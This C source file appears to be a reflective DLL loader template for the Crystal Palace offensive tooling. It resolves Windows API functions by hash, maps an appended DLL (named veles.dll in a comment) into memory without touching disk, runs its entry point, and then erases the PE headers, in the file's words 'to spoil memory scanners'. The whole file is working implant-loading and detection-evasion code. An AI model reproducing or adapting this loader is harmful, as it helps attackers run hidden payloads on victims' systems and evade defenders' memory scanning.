/*
 * Copyright 2025 Raphael Mudge, Adversary Fan Fiction Writers Guild
 *
 * Redistribution and use in source and binary forms, with or without modification, are
 * permitted provided that the following conditions are met:
 *
 * 1. Redistributions of source code must retain the above copyright notice, this list of
 * conditions and the following disclaimer.
 *
 * 2. Redistributions in binary form must reproduce the above copyright notice, this list of
 * conditions and the following disclaimer in the documentation and/or other materials provided
 * with the distribution.
 *
 * 3. Neither the name of the copyright holder nor the names of its contributors may be used to
 * endorse or promote products derived from this software without specific prior written
 * permission.
 *
 * THIS SOFTWARE IS PROVIDED BY THE COPYRIGHT HOLDERS AND CONTRIBUTORS "AS IS" AND ANY EXPRESS
 * OR IMPLIED WARRANTIES, INCLUDING, BUT NOT LIMITED TO, THE IMPLIED WARRANTIES OF
 * MERCHANTABILITY AND FITNESS FOR A PARTICULAR PURPOSE ARE DISCLAIMED. IN NO EVENT SHALL THE
 * COPYRIGHT HOLDER OR CONTRIBUTORS BE LIABLE FOR ANY DIRECT, INDIRECT, INCIDENTAL, SPECIAL,
 * EXEMPLARY, OR CONSEQUENTIAL DAMAGES (INCLUDING, BUT NOT LIMITED TO, PROCUREMENT OF
 * SUBSTITUTE GOODS OR SERVICES; LOSS OF USE, DATA, OR PROFITS; OR BUSINESS INTERRUPTION)
 * HOWEVER CAUSED AND ON ANY THEORY OF LIABILITY, WHETHER IN CONTRACT, STRICT LIABILITY, OR
 * TORT (INCLUDING NEGLIGENCE OR OTHERWISE) ARISING IN ANY WAY OUT OF THE USE OF THIS SOFTWARE,
 * EVEN IF ADVISED OF THE POSSIBILITY OF SUCH DAMAGE.
 */

#include <windows.h>
#include "tcg.h"
#include "peload.h"

/*
 * This is our opt-in Dynamic Function Resolution resolver. It turns MODULE$Function into pointers.
 * See dfr "resolve" "ror13" in loader.spec
 */
FARPROC resolve(DWORD modHash, DWORD funcHash) {
    HANDLE hModule = findModuleByHash(modHash);
    return findFunctionByHash(hModule, funcHash);
}

/*
 * This is our opt-in function to help fix ptrs in x86 PIC. See fixptrs _caller" in loader.spec
 */
#ifdef WIN_X86
__declspec(noinline) ULONG_PTR caller(VOID) { return (ULONG_PTR)WIN_GET_CALLER(); }
#endif

/*
 * This is the Crystal Palace convention for getting ahold of data linked with this loader.
 */
char __DLLDATA__[0] __attribute__((section("my_data")));

char *findAppendedDLL() { return (char *)&__DLLDATA__; }

/*
 * Our reflective loader itself, have fun, go nuts!
 *
 * The mapping strategy is ported from the main loader's PE processor
 * (plugins/processor/pe): validate, allocate RW (not one big RWX block,
 * preferred base first), map + relocate, resolve imports, apply per-section
 * protections, run TLS callbacks, execute, then erase the mapped headers.
 */
void go() {
    char *dst;
    char *src;
    DLLDATA data;
    IMPORTFUNCS funcs;
    DLLMAIN_FUNC entry;

    /* find our DLL appended to this PIC */
    src = findAppendedDLL();

    /* sanity check it's a PE we know how to map */
    if (!ValidateImage(src)) return;

    /* parse our DLL! */
    ParseDLL(src, &data);

    /* allocate RW memory for it, at its preferred base if we can get it */
    dst = AllocateImage(&data);
    if (dst == NULL) return;

    /* load the damned thing (headers, sections, relocations) */
    LoadDLL(&data, src, dst);

    /* setup our IMPORTFUNCS data structure */
    funcs.GetProcAddress = GetProcAddress;
    funcs.LoadLibraryA = LoadLibraryA;

    /* process the imports */
    ProcessImports(&funcs, &data, dst);

    /* give each section the least permissive protection it needs */
    SetSectionPermissions(&data, dst);

    /* run TLS callbacks like ntdll would */
    RunTlsCallbacks(&data, dst);

    /* resolve our entry point */
    entry = EntryPoint(&data, dst);

    /* pass execution to our DLL. unlike the main loader's PE processor (which
     * maps a fetched second stage), we map veles.dll itself and its DllMain
     * walks our mapped headers (FindResourceA etc.), so the headers have to
     * stay intact until it returns. */
    entry((HINSTANCE)dst, DLL_PROCESS_ATTACH, NULL);

    /* erase the mapped PE headers to spoil memory scanners */
    EraseHeaders(&data, dst);
}
